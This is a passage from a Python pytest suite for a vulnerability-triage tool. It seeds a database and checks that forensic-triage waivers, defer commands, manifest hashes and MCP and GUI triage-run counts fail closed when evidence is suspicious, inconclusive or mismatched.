            INSERT OR REPLACE INTO triage_runs (
                triage_id, run_id, handoff_id, created_at_utc, updated_at_utc,
                schema_version, status, verdict, selector_json,
                target_asset_ids_json, target_finding_ids_json, playbook_ids_json,
                routing_trace_json, plan_sha256, manifest_sha256, plan_json,
                manifest_json, bundle_path, ioc_hit_count, metadata_json
            ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
            """,
            [
                "trg_v1_ffffffffffffffff",
                "run-fv03",
                None,
                "2026-06-02T00:00:00Z",
                "2026-06-02T00:05:00Z",
                "TriagePlan@1.0",
                "PACKED",
                VERDICT_SUSPICIOUS,
                "{}",
                json.dumps(["ast-edge-linux-01"]),
                json.dumps(["f-3day-linux-01"]),
                json.dumps(["linux_os_baseline"]),
                "{}",
                "sha256:" + "1" * 64,
                "sha256:" + "2" * 64,
                json.dumps({"triage_id": "trg_v1_ffffffffffffffff", "run_id": "run-fv03"}),
                json.dumps({"triage_id": "trg_v1_ffffffffffffffff", "run_id": "run-fv03"}),
                None,
                1,
                "{}",
            ],
        )

    # TriageDecisionPass MUST invalidate older clean waiver!
    st_susp, sj_susp = _run_triage()
    assert st_susp == "deferred_invalidated"
    assert "forensic_triage_not_clean" in sj_susp["violated_predicates"]

    # diff_assumptions MUST invalidate older clean waiver!
    with VppDatabase(db_path, read_only=False) as rw_db:
        rw_db.execute(
            """
            UPDATE triage_decisions
            SET decision_status = 'deferred_valid',
                assumed_state_json = ?
            WHERE run_id = 'run-fv03' AND finding_id = 'f-3day-linux-01'
            """,
            [
                json.dumps(
                    {
                        "decision_id": "dec-fv03-3day",
                        "assumed_state": {"in_kev": True, "internet_facing": True},
                        "expires_at": future_exp,
                        "violated_predicates": [],
                        "reasons": [],
                        "forensic_evidence": waiver_entry["forensic_evidence"],
                    }
                )
            ],
        )
        _re_evaluate_stored_triage_assumptions(rw_db, "run-fv03", "run-fv03")
        da_susp = rw_db.execute(
            "SELECT decision_status, assumed_state_json FROM triage_decisions WHERE run_id = 'run-fv03' AND finding_id = 'f-3day-linux-01'"
        ).fetchone()
        assert da_susp is not None and da_susp[0] == "deferred_invalidated"
        assert "forensic_triage_not_clean" in json.loads(str(da_susp[1]))["violated_predicates"]

    # TUI VppApp._lookup_verified_forensic_evidence_for_finding MUST return None when SUSPICIOUS exists!
    app = VppApp(db_path=db_path, run_id="run-fv03", output_dir=tmp_path)
    with VppDatabase(db_path, read_only=True) as ro_db:
        tui_fe = app._lookup_verified_forensic_evidence_for_finding(
            ro_db,
            {"asset_id": "ast-edge-linux-01", "finding_id": "f-3day-linux-01"},
        )
    assert tui_fe is None


def test_fv04b_defer_triage_manifest_strict_asset_and_rule_scope_fail_closed(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """FV-04b: vpp defer --triage-manifest rejects mismatched hostnames, non-CVE rule IDs, and unpinned wildcards."""
    monkeypatch.chdir(tmp_path)
    db_path = _seed_bod_workspace_db(tmp_path / "fv04b.vpp.db", run_id="run-fv04b")
    with VppDatabase(db_path, read_only=True) as ro_db:
        plan = build_triage_plan(ro_db, run_id="run-fv04b", ml_mode="off")
    arts = _write_collected_artifacts_for_plan(plan, tmp_path / "fv04b_arts", mode="clean")
    clean_dir = tmp_path / "fv04b_clean_ev"
    pack_triage_evidence(plan=plan, artifacts_source=arts, output_dir=clean_dir)

    # (a) Mismatched hostname + non-CVE rule ID -> exit 2 and ZERO fragment written
    frag_mismatch = tmp_path / "mismatch_frag.yaml"
    with pytest.raises(VppError) as exc_mm:
        run_defer_command(
            get_args(
                [
                    "defer",
                    "--portable",
                    "--asset",
                    "other-host.prod.test",
                    "--id",
                    "RULE-1",
                    "--status",
                    "deferred",
                    "--rationale",
                    "Mismatched hostname and rule",
                    "--owner",
                    "secops@acme.test",
                    "--output-fragment",
                    str(frag_mismatch),
                    "--triage-manifest",
                    str(clean_dir),
                ]
            )
        )
    assert exc_mm.value.exit_code == 2
    assert not frag_mismatch.exists()

    # (b) Verified hostname BUT unverified non-CVE rule ID -> exit 2 and ZERO fragment written
    frag_bad_rule = tmp_path / "bad_rule_frag.yaml"
    with pytest.raises(VppError) as exc_rule:
        run_defer_command(
            get_args(
                [
                    "defer",
                    "--portable",
                    "--asset",
                    "edge-api-01.prod.test",
                    "--id",
                    "RULE-1",
                    "--status",
                    "deferred",
                    "--rationale",
                    "Mismatched non-CVE rule",
                    "--owner",
                    "secops@acme.test",
                    "--output-fragment",
                    str(frag_bad_rule),
                    "--triage-manifest",
                    str(clean_dir),
                ]
            )
        )
    assert exc_rule.value.exit_code == 2
    assert not frag_bad_rule.exists()

    # (c) Wildcard --asset '*' without --asset-id -> exit 2 and ZERO fragment written
    frag_wild = tmp_path / "wild_frag.yaml"
    with pytest.raises(VppError) as exc_wild:
        run_defer_command(
            get_args(
                [
                    "defer",
                    "--portable",
                    "--asset",
                    "*",
                    "--id",
                    "CVE-2024-3094",
                    "--status",
                    "deferred",
                    "--rationale",
                    "Wildcard without --asset-id",
                    "--owner",
                    "secops@acme.test",
                    "--output-fragment",
                    str(frag_wild),
                    "--triage-manifest",
                    str(clean_dir),
                ]
            )
        )
    assert exc_wild.value.exit_code == 2
    assert not frag_wild.exists()

    # (d) Valid hostname + valid scope.finding_id passes cleanly!
    frag_ok = tmp_path / "valid_finding_frag.yaml"
    rc_ok = run_defer_command(
        get_args(
            [
                "defer",
                "--portable",
                "--asset",
                "edge-api-01.prod.test",
                "--id",
                "f-3day-linux-01",
                "--status",
                "deferred",
                "--rationale",
                "Verified host + finding id",
                "--owner",
                "secops@acme.test",
                "--output-fragment",
                str(frag_ok),
                "--triage-manifest",
                str(clean_dir),
            ]
        )
    )
    assert rc_ok == 0
    assert frag_ok.is_file()


def test_fv04c_untruncated_3day_kpis_mcp_and_gui_when_limit_smaller_than_runs(
    tmp_path: Path,
) -> None:
    """FV-04c: vpp_list_triage_runs(limit=1) & GET /api/triage-runs?limit=1 return full-run 3-day KPIs."""
    from vulnparse_pin.ui.gui_server import GuiServerConfig

    ws_dir = tmp_path / "fv04c_ws"
    ws_dir.mkdir(parents=True, exist_ok=True)
    db_path = _seed_bod_workspace_db(ws_dir / "fv04c.vpp.db", run_id="run-fv04c")

    # Add a second 3-day finding + 2 triage runs (older SUSPICIOUS covering fid-1, newer CLEAN covering both)
    with VppDatabase(db_path, read_only=False) as rw_db:
        rw_db.execute(
            """
            INSERT OR REPLACE INTO findings (
                run_id, finding_id, asset_id, scoring_track, primary_cve,
                cves_json, cwes_json, title, description, solution, affected_port,
                protocol, service_name, location_uri, package_purl, scanner_severity,
                detection_mode, signal_reliability, source_format
            ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
            """,
            [
                "run-fv04c",
                "f-3day-linux-02",
                "ast-edge-linux-01",
                "cve_threat",
                "CVE-2024-4577",
                json.dumps(["CVE-2024-4577"]),
                json.dumps(["CWE-78"]),
                "Second 3-Day Edge RCE",
                "Second internet-facing 3-day KEV.",
                "Patch package",
                443,
                "tcp",
                "https",
                "https://edge-api-01.prod.test/api",
                "pkg:deb/debian/php@8.2.0",
                "Critical",
                "credentialed_host",
                1.0,
                "nessus",
            ],
        )
        rw_db.execute(
            """
            INSERT OR REPLACE INTO triage_decisions (
                run_id, finding_id, asset_id, profile, priority_tier, oal_compat,
                ssvc_action, sla_bucket, sla_days, decision_status, assumed_state_json,
                rationale_summary
            ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
            """,
            [
                "run-fv04c",
                "f-3day-linux-02",
                "ast-edge-linux-01",
                "bod-26-04",
                "P1",
                "OAL-1",
                "Act",
                "3-day + Forensic Triage",
                3,
                "active",
                "{}",
                "BOD 26-04 3-day forensic triage required",
            ],
        )
        # Older SUSPICIOUS run covering f-3day-linux-01
        rw_db.execute(
            """
            INSERT OR REPLACE INTO triage_runs (
                triage_id, run_id, handoff_id, created_at_utc, updated_at_utc,
                schema_version, status, verdict, selector_json,
                target_asset_ids_json, target_finding_ids_json, playbook_ids_json,
                routing_trace_json, plan_sha256, manifest_sha256, plan_json,
                manifest_json, bundle_path, ioc_hit_count, metadata_json
            ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
            """,
            [
                "trg_v1_1111111111111111",
                "run-fv04c",
                None,
                "2026-06-01T00:01:00Z",
                "2026-06-01T00:01:00Z",
                "TriagePlan@1.0",
                "PACKED",
                VERDICT_SUSPICIOUS,
                "{}",
                json.dumps(["ast-edge-linux-01"]),
                json.dumps(["f-3day-linux-01"]),
                json.dumps(["linux_os_baseline"]),
                "{}",
                "sha256:" + "1" * 64,
                "sha256:" + "2" * 64,
                json.dumps({"triage_id": "trg_v1_1111111111111111", "run_id": "run-fv04c"}),
                json.dumps({"triage_id": "trg_v1_1111111111111111", "run_id": "run-fv04c"}),
                None,
                1,
                "{}",
            ],
        )
        # Newer CLEAN run covering BOTH f-3day-linux-01 and f-3day-linux-02
        rw_db.execute(
            """
            INSERT OR REPLACE INTO triage_runs (
                triage_id, run_id, handoff_id, created_at_utc, updated_at_utc,
                schema_version, status, verdict, selector_json,
                target_asset_ids_json, target_finding_ids_json, playbook_ids_json,
                routing_trace_json, plan_sha256, manifest_sha256, plan_json,
                manifest_json, bundle_path, ioc_hit_count, metadata_json
            ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
            """,
            [
                "trg_v1_2222222222222222",
                "run-fv04c",
                None,
                "2026-06-01T00:05:00Z",
                "2026-06-01T00:05:00Z",
                "TriagePlan@1.0",
                "VERIFIED",
                VERDICT_CLEAN,
                "{}",
                json.dumps(["ast-edge-linux-01"]),
                json.dumps(["f-3day-linux-01", "f-3day-linux-02"]),
                json.dumps(["linux_os_baseline"]),
                "{}",
                "sha256:" + "3" * 64,
                "sha256:" + "4" * 64,
                json.dumps({"triage_id": "trg_v1_2222222222222222", "run_id": "run-fv04c"}),
                json.dumps({"triage_id": "trg_v1_2222222222222222", "run_id": "run-fv04c"}),
                None,
                0,
                "{}",
            ],
        )

    # MCP vpp_list_triage_runs(limit=1)
    disp = McpToolDispatcher(McpServerConfig(db_path=db_path, allow_write=False, workspace_root=ws_dir))
    mcp_res = disp.call_tool("vpp_list_triage_runs", {"run_id": "run-fv04c", "limit": 1})
    assert mcp_res["isError"] is False
    sc = mcp_res["structuredContent"]
    assert len(sc["triage_runs"]) == 1
    assert sc["returned_triage_run_count"] == 1
    assert sc["triage_run_count"] == 2
    assert sc["truncated"] is True
    assert sc["three_day_total"] == 2
    assert sc["covered_3day_findings"] == 2
    assert sc["suspicious_3day_findings"] == 1
    assert sc["verified_clean_3day_findings"] == 1
    assert sc["unverified_3day_findings"] == 1

    # GUI GET /api/triage-runs?limit=1
    cfg = GuiServerConfig(db_path=db_path, run_id="run-fv04c", allow_write=False, workspace_root=ws_dir)
    with _running_gui_server(cfg) as srv:
        port = srv.server_address[1]
        conn = http.client.HTTPConnection("127.0.0.1", port, timeout=5)
        try:
            conn.request("GET", "/api/triage-runs?limit=1", headers={"Host": f"127.0.0.1:{port}"})
            resp = conn.getresponse()
            body = json.loads(resp.read().decode("utf-8"))
            assert resp.status == 200
            assert body["ok"] is True
            assert len(body["triage_runs"]) == 1
            assert body["returned_triage_run_count"] == 1
            assert body["triage_run_count"] == 2
            assert body["truncated"] is True
            assert body["three_day_total"] == 2
            assert body["covered_3day_findings"] == 2
            assert body["suspicious_3day_findings"] == 1
            assert body["verified_clean_3day_findings"] == 1
            assert body["unverified_3day_findings"] == 1
        finally:
            conn.close()


# ---------------------------------------------------------------------------
# 11. Phase 4 Pass-2 Edge-Case Gates (FV2-01, FV2-02, FV2-03 & UI Polish)
# ---------------------------------------------------------------------------


def test_fv2_01_save_triage_run_guards_and_manifest_sha256_required_for_clean_credit(
    tmp_path: Path,
) -> None:
    """FV2-01: save_triage_run blocks forged status/verdict; NULL/empty/bad manifest_sha256 never credits clean."""
    ws_dir = tmp_path / "fv201_ws"
    ws_dir.mkdir(parents=True, exist_ok=True)
    db_path = _seed_bod_workspace_db(ws_dir / "fv201.vpp.db", run_id="r-base", created_at_utc="2026-06-01T00:00:00Z")
    _seed_bod_workspace_db(db_path, run_id="r-target", created_at_utc="2026-06-02T00:00:00Z")

    with VppDatabase(db_path, read_only=False) as rw_db:
        base_plan = build_triage_plan(rw_db, run_id="r-target", ml_mode="off")

        # (a) Forged status/verdict rejected by save_triage_run
        for forged_overrides in (
            {"status": "packed"},
            {"status": "VERIFIED"},
            {"status": "PLANNED", "verdict": VERDICT_CLEAN},
            {"status": "PLANNED", "verdict": VERDICT_SUSPICIOUS},
        ):
            forged_plan = {**base_plan, "triage_id": "trg_v1_deadbeef00000001", **forged_overrides}
            with pytest.raises(ValueError):
                save_triage_run(rw_db, run_id="r-target", plan=forged_plan)

        # Legitimate initial statuses ("PLANNED" and "no_matching_findings") succeed
        ok_planned = {**base_plan, "triage_id": "trg_v1_aaaa000000000001", "status": "PLANNED"}
        ok_planned.pop("verdict", None)
        save_triage_run(rw_db, run_id="r-target", plan=ok_planned)

        ok_empty = {
            **base_plan,
            "triage_id": "trg_v1_aaaa000000000002",
            "status": "no_matching_findings",
            "targets": [],
            "target_asset_ids": [],
            "target_finding_ids": [],
        }
        ok_empty.pop("verdict", None)
        save_triage_run(rw_db, run_id="r-target", plan=ok_empty)

        # (b) CLEAN_NO_IOC_DETECTED + VERIFIED rows with NULL/empty/malformed manifest_sha256 MUST NOT credit clean
        for bad_sha in (None, "", "not-a-valid-sha256", "sha256:1234"):
            rw_db.execute(
                """
                UPDATE triage_runs
                SET status = 'VERIFIED',
                    verdict = ?,
                    manifest_sha256 = ?,
                    updated_at_utc = '2026-06-02T00:05:00Z'
                WHERE run_id = 'r-target' AND triage_id = 'trg_v1_aaaa000000000001'
                """,
                [VERDICT_CLEAN, bad_sha],
            )
            rep_bad = DiffEngine(rw_db).compare("r-base", "r-target")
            assert "f-3day-linux-01" in rep_bad.unverified_3day_finding_ids
            assert evaluate_fail_gate(rep_bad, "triage-unverified") == 2

    # Verify MCP vpp_list_triage_runs also refuses crediting malformed manifest_sha256
    disp = McpToolDispatcher(McpServerConfig(db_path=db_path, allow_write=False, workspace_root=ws_dir))
    mcp_bad = disp.call_tool("vpp_list_triage_runs", {"run_id": "r-target"})
    assert mcp_bad["structuredContent"]["verified_clean_3day_findings"] == 0
    assert mcp_bad["structuredContent"]["unverified_3day_findings"] == 1

    # (c) Valid 64-hex manifest_sha256 credits clean across BOTH DiffEngine and vpp_list_triage_runs
    with VppDatabase(db_path, read_only=False) as rw_db:
        rw_db.execute(
            """
            UPDATE triage_runs
            SET manifest_sha256 = ?
            WHERE run_id = 'r-target' AND triage_id = 'trg_v1_aaaa000000000001'
            """,
            ["sha256:" + "a" * 64],
        )
        rep_ok = DiffEngine(rw_db).compare("r-base", "r-target")
        assert rep_ok.unverified_3day_finding_ids == []
        assert evaluate_fail_gate(rep_ok, "triage-unverified") == 0

    mcp_ok = disp.call_tool("vpp_list_triage_runs", {"run_id": "r-target"})
    assert mcp_ok["structuredContent"]["verified_clean_3day_findings"] == 1
    assert mcp_ok["structuredContent"]["unverified_3day_findings"] == 0


def test_fv2_02_same_second_and_empty_timestamp_non_clean_tie_breaks_fail_closed(
    tmp_path: Path,
) -> None:
    """FV2-02: Same-second T1==T1 and empty timestamp non-clean packed rows override CLEAN fail-closed everywhere."""
    from vulnparse_pin.cli.subcommands.diff_assumptions import _re_evaluate_stored_triage_assumptions
    from vulnparse_pin.ui.app import VppApp

    ws_dir = tmp_path / "fv202_ws"
    ws_dir.mkdir(parents=True, exist_ok=True)
    db_path = _seed_bod_workspace_db(ws_dir / "fv202.vpp.db", run_id="r-base", created_at_utc="2026-06-01T00:00:00Z")
    _seed_bod_workspace_db(db_path, run_id="r-target", created_at_utc="2026-06-01T00:00:00Z")
    future_exp = _future_iso_date(90)
    clean_tid = "trg_v1_aaaa111111111111"
    clean_sha = "sha256:" + "a" * 64
    inc_tid = "trg_v1_bbbb222222222222"
    same_ts = "2026-06-01T00:05:00Z"

    with VppDatabase(db_path, read_only=False) as rw_db:
        rw_db.execute(
            """
            INSERT OR REPLACE INTO triage_runs (
                triage_id, run_id, handoff_id, created_at_utc, updated_at_utc,
                schema_version, status, verdict, selector_json,
                target_asset_ids_json, target_finding_ids_json, playbook_ids_json,
                routing_trace_json, plan_sha256, manifest_sha256, plan_json,
                manifest_json, bundle_path, ioc_hit_count, metadata_json
            ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
            """,
            [
                clean_tid,
                "r-target",
                None,
                "2026-06-01T00:00:00Z",
                same_ts,
                "TriagePlan@1.0",
                "VERIFIED",
                VERDICT_CLEAN,
                "{}",
                json.dumps(["ast-edge-linux-01"]),
                json.dumps(["f-3day-linux-01"]),
                json.dumps(["linux_os_baseline"]),
                "{}",
                "sha256:" + "0" * 64,
                clean_sha,
                json.dumps({"triage_id": clean_tid, "run_id": "r-target"}),
                json.dumps({"triage_id": clean_tid, "run_id": "r-target"}),
                None,
                0,
                "{}",
            ],
        )

    waiver_entry = {
        "id": "dec-fv202-3day",
        "asset_id": "ast-edge-linux-01",
        "cve_or_rule_id": "CVE-2024-3094",
        "status": "deferred",
        "rationale": "FV2-02 tie-break check.",
        "owner": "secops@acme.test",
        "expires_at": future_exp,
        "assumptions": {"in_kev": True, "internet_facing": True},
        "forensic_evidence": {
            "triage_id": clean_tid,
            "manifest_sha256": clean_sha,
            "verdict": VERDICT_CLEAN,
        },
    }
    logger = LoggerWrapper(log_file=str(tmp_path / "fv202.log"))
    pfh = PermFileHandler(
        logger,
        root_dir=tmp_path,
        allowed_roots=[tmp_path],
        enforce_roots_on_read=False,
        enforce_roots_on_write=False,
    )
    app = VppApp(db_path=db_path, run_id="r-target", output_dir=tmp_path)
    disp = McpToolDispatcher(McpServerConfig(db_path=db_path, allow_write=False, workspace_root=ws_dir))

    def _assert_all_5_surfaces_fail_closed() -> None:
        reg = DecisionsRegistry([waiver_entry])
        with VppDatabase(db_path, read_only=False) as db:
            ctx = RunContext(
                paths=AppPaths.resolve(portable=True),
                pfh=pfh,
                logger=logger,
                services=Services(db=db, run_id="r-target", decisions_registry=reg),
                db=db,
                run_id="r-target",
                decisions_registry=reg,
            )
            TriageDecisionPass(profile="bod-26-04", decisions_registry=reg).run(ctx)
            tp_row = db.execute(
                "SELECT decision_status, assumed_state_json FROM triage_decisions WHERE run_id = 'r-target' AND finding_id = 'f-3day-linux-01'"
            ).fetchone()
            assert tp_row is not None and tp_row[0] == "deferred_invalidated"
            assert "forensic_triage_not_clean" in json.loads(str(tp_row[1]))["violated_predicates"]

            # diff_assumptions
            db.execute(
                "UPDATE triage_decisions SET decision_status = 'deferred_valid', assumed_state_json = ? "
                "WHERE run_id = 'r-target' AND finding_id = 'f-3day-linux-01'",
                [
                    json.dumps(
                        {
                            "decision_id": "dec-fv202-3day",
                            "assumed_state": {"in_kev": True, "internet_facing": True},
                            "expires_at": future_exp,
                            "violated_predicates": [],
                            "reasons": [],
                            "forensic_evidence": waiver_entry["forensic_evidence"],
                        }
                    )
                ],
            )
            _re_evaluate_stored_triage_assumptions(db, "r-target", "r-target")
            da_row = db.execute(
                "SELECT decision_status, assumed_state_json FROM triage_decisions WHERE run_id = 'r-target' AND finding_id = 'f-3day-linux-01'"
            ).fetchone()
            assert da_row is not None and da_row[0] == "deferred_invalidated"
            assert "forensic_triage_not_clean" in json.loads(str(da_row[1]))["violated_predicates"]

            # DiffEngine
            rep = DiffEngine(db).compare("r-base", "r-target")
            assert "f-3day-linux-01" in rep.unverified_3day_finding_ids
            assert evaluate_fail_gate(rep, "triage-unverified") == 2

            # TUI
            assert app._lookup_verified_forensic_evidence_for_finding(
                db, {"asset_id": "ast-edge-linux-01", "finding_id": "f-3day-linux-01"}
            ) is None

        # MCP vpp_list_triage_runs
        mcp_res = disp.call_tool("vpp_list_triage_runs", {"run_id": "r-target"})
        assert mcp_res["structuredContent"]["verified_clean_3day_findings"] == 0
        assert mcp_res["structuredContent"]["unverified_3day_findings"] == 1

    # (a) Same-second tie T1 == T1 (CLEAN + INCONCLUSIVE_MISSING_ARTIFACTS)
    with VppDatabase(db_path, read_only=False) as rw_db:
        rw_db.execute(
            """
            INSERT OR REPLACE INTO triage_runs (
                triage_id, run_id, handoff_id, created_at_utc, updated_at_utc,
                schema_version, status, verdict, selector_json,
                target_asset_ids_json, target_finding_ids_json, playbook_ids_json,
                routing_trace_json, plan_sha256, manifest_sha256, plan_json,
                manifest_json, bundle_path, ioc_hit_count, metadata_json
            ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
            """,
            [
                inc_tid,
                "r-target",
                None,
                "2026-06-01T00:00:00Z",
                same_ts,
                "TriagePlan@1.0",
                "PACKED",
                VERDICT_INCONCLUSIVE,
                "{}",
                json.dumps(["ast-edge-linux-01"]),
                json.dumps(["f-3day-linux-01"]),
                json.dumps(["linux_os_baseline"]),
                "{}",
                "sha256:" + "1" * 64,
                "sha256:" + "b" * 64,
                json.dumps({"triage_id": inc_tid, "run_id": "r-target"}),
                json.dumps({"triage_id": inc_tid, "run_id": "r-target"}),
                None,
                0,
                "{}",
            ],
        )
    _assert_all_5_surfaces_fail_closed()

    # (b) Empty timestamp "" on INCONCLUSIVE row STILL fails closed across all 5 surfaces
    with VppDatabase(db_path, read_only=False) as rw_db:
        rw_db.execute(
            "UPDATE triage_runs SET updated_at_utc = '' WHERE run_id = 'r-target' AND triage_id = ?",
            [inc_tid],
        )
    _assert_all_5_surfaces_fail_closed()


def test_fv2_03_multi_target_defer_pair_validation_clone_precheck_and_ui_truncation(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """FV2-03: Multi-target defer pair check, clone_run_for_re_enrichment pre-check, and UI truncation notice."""
    from vulnparse_pin.core.diff_engine import clone_run_for_re_enrichment

    monkeypatch.chdir(tmp_path)
    db_path = _seed_bod_workspace_db(tmp_path / "fv203.vpp.db", run_id="run-fv203")

    # Add second 3-day asset (host-b) with distinct finding f-b1 / CVE-2021-34473
    with VppDatabase(db_path, read_only=False) as rw_db:
        conn = rw_db.conn
        conn.execute(
            """
            INSERT OR REPLACE INTO assets (
                run_id, asset_id, canonical_key, hostname, ip_address, os,
                declared_criticality, derived_criticality, internet_facing,
                owner, env_tags_json, inventory_status, matched_rule_id, open_ports_json
            ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
            """,
            [
                "run-fv203",
                "ast-host-b",
                "host:host-b.prod.test",
                "host-b.prod.test",
                "198.51.100.22",
                "Ubuntu 24.04 Linux",
                "critical",
                "critical",
                True,
                "secops@acme.test",
                '["prod"]',
                "matched",
                "rule-edge-prod",
                "[443]",
            ],
        )
        conn.execute(
            """
            INSERT OR REPLACE INTO findings (
                run_id, finding_id, asset_id, scoring_track, primary_cve,
                cves_json, cwes_json, title, description, solution, affected_port,
                protocol, service_name, location_uri, package_purl, scanner_severity,
                detection_mode, signal_reliability, source_format
            ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
            """,
            [
                "run-fv203",
                "f-b1",
                "ast-host-b",
                "cve_threat",
                "CVE-2021-34473",
                json.dumps(["CVE-2021-34473"]),
                json.dumps(["CWE-918"]),
                "Host B Edge SSRF RCE",
                "Internet-facing edge host B KEV.",
                "Patch package",
                443,
                "tcp",
                "https",
                "https://host-b.prod.test/",
                "pkg:deb/debian/nginx@1.24.0",
                "Critical",
                "credentialed_host",
                1.0,
                "nessus",
            ],
        )
        conn.execute(
            "INSERT OR IGNORE INTO finding_cves (run_id, finding_id, cve_id) VALUES (?, ?, ?)",
            ["run-fv203", "f-b1", "CVE-2021-34473"],
        )
        conn.execute(
            """
            INSERT OR REPLACE INTO triage_decisions (
                run_id, finding_id, asset_id, profile, priority_tier, oal_compat,
                ssvc_action, sla_bucket, sla_days, decision_status, assumed_state_json,
                rationale_summary
            ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
            """,
            [
                "run-fv203",
                "f-b1",
                "ast-host-b",
                "bod-26-04",
                "P1",
                "OAL-1",
                "Act",
                "3-day + Forensic Triage",
                3,
                "active",
                "{}",
                "BOD 26-04 3-day forensic triage required",
            ],
        )
        plan_2t = build_triage_plan(rw_db, run_id="run-fv203", ml_mode="off")
        assert len(plan_2t["targets"]) == 2
        save_triage_run(rw_db, run_id="run-fv203", plan=plan_2t)

    arts_2t = _write_collected_artifacts_for_plan(plan_2t, tmp_path / "fv203_arts", mode="clean")
    ev_2t = tmp_path / "fv203_ev"
    pack_triage_evidence(plan=plan_2t, artifacts_source=arts_2t, output_dir=ev_2t)

    # (a) Cross-target mixes (host-a + host-b's CVE, host-a + host-b's finding_id, pinned ast-edge-linux-01 + host-b's CVE) MUST fail closed
    for idx, extra_args in enumerate(
        (
            ["--asset", "edge-api-01.prod.test", "--id", "CVE-2021-34473"],
            ["--asset", "edge-api-01.prod.test", "--id", "f-b1"],
            ["--asset", "edge-api-01.prod.test", "--asset-id", "ast-edge-linux-01", "--id", "CVE-2021-34473"],
            ["--asset", "host-b.prod.test", "--id", "CVE-2024-3094"],
        )
    ):
        frag_bad = tmp_path / f"fv203_bad_{idx}.yaml"
        with pytest.raises(VppError) as exc_pair:
            run_defer_command(
                get_args(
                    [
                        "defer",
                        "--portable",
                        *extra_args,
                        "--status",
                        "deferred",
                        "--rationale",
                        "Cross-target mix must fail closed",
                        "--owner",
                        "secops@acme.test",
                        "--output-fragment",
                        str(frag_bad),
                        "--triage-manifest",
                        str(ev_2t),
                    ]
                )
            )
        assert exc_pair.value.exit_code == 2
        assert not frag_bad.exists()

    # (b) Matching pairs (host-a + CVE-2024-3094 AND host-b + f-b1) succeed!
    frag_ok_a = tmp_path / "fv203_ok_a.yaml"
    assert (
        run_defer_command(
            get_args(
                [
                    "defer",
                    "--portable",
                    "--asset",
                    "edge-api-01.prod.test",
                    "--id",
                    "CVE-2024-3094",
                    "--status",
                    "deferred",
                    "--rationale",
                    "Matched pair A",
                    "--owner",
                    "secops@acme.test",
                    "--output-fragment",
                    str(frag_ok_a),
                    "--triage-manifest",
                    str(ev_2t),
                ]
            )
        )
        == 0
    )
    assert frag_ok_a.is_file()

    frag_ok_b = tmp_path / "fv203_ok_b.yaml"
    assert (
        run_defer_command(
            get_args(
                [
                    "defer",
                    "--portable",
                    "--asset",
                    "host-b.prod.test",
                    "--id",
                    "f-b1",
                    "--status",
                    "deferred",
                    "--rationale",
                    "Matched pair B",
                    "--owner",
                    "secops@acme.test",
                    "--output-fragment",
                    str(frag_ok_b),
                    "--triage-manifest",
                    str(ev_2t),
                ]
            )
        )
        == 0
    )
    assert frag_ok_b.is_file()

    # (c) FV2-03b: clone_run_for_re_enrichment refuses pre-existing triage_runs rows in destination run_id
    with VppDatabase(db_path, read_only=False) as rw_db:
        rw_db.execute(
            """
            INSERT INTO triage_runs (
                triage_id, run_id, handoff_id, created_at_utc, updated_at_utc,
                schema_version, status, verdict, selector_json,
                target_asset_ids_json, target_finding_ids_json, playbook_ids_json,
                routing_trace_json, plan_sha256, manifest_sha256, plan_json,
                manifest_json, bundle_path, ioc_hit_count, metadata_json
            ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
            """,
            [
                "trg_v1_9999999999999999",
                "run-dest-collision",
                None,
                "2026-06-01T00:00:00Z",
                "2026-06-01T00:00:00Z",
                "TriagePlan@1.0",
                "PLANNED",
                None,
                "{}",
                "[]",
                "[]",
                "[]",
                "{}",
                "sha256:" + "0" * 64,
                None,
                "{}",
                None,
                None,
                0,
                "{}",
            ],
        )
        with pytest.raises(ValueError, match="pre-existing triage_runs"):
            clone_run_for_re_enrichment(rw_db, "run-fv203", "run-dest-collision")

    # (d) P3 UI polish: workbench HTML exposes plain-text truncation notice with zero innerHTML
    wb_html = render_workbench_html(mode="mcp")
    assert "recorded triage runs." in wb_html
    assert "trData.truncated" in wb_html
    assert "innerhtml" not in wb_html.lower()


# ---------------------------------------------------------------------------
# Phase 2 Pre-Release SSDLC Slice B Gates (F-PR-01, F-PR-03, F-PR-04, F-PR-07, F-PR-08)
# ---------------------------------------------------------------------------


def test_diff_decisions_enforces_bod_3day_triage_attestation(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """F-PR-04: vpp diff --decisions cannot flip BOD 26-04 3-day waivers valid without DB triage_runs attestation."""
    import io
    from ruamel.yaml import YAML

    from vulnparse_pin.core.passes.Triage.triage_pass import _reconcile_decision_registry

    monkeypatch.chdir(tmp_path)
    db_path = tmp_path / "ws_pr04_diff_dec.vpp.db"
    _seed_bod_workspace_db(db_path, run_id="r-base", created_at_utc="2026-06-01T00:00:00Z")
    _seed_bod_workspace_db(db_path, run_id="r-target", created_at_utc="2026-06-02T00:00:00Z")
    future_exp = _future_iso_date(90)
    clean_tid = "trg_v1_c0ffee0123456789"
    clean_sha = "sha256:" + "a" * 64
    wrong_sha = "sha256:" + "b" * 64

    # Seed DB target row as deferred_invalidated (unverified)
    with VppDatabase(db_path, read_only=False) as rw_db:
        rw_db.execute(
            "UPDATE triage_decisions SET decision_status = 'deferred_invalidated', "
            "decision_id = 'dec-pr04-3day', "
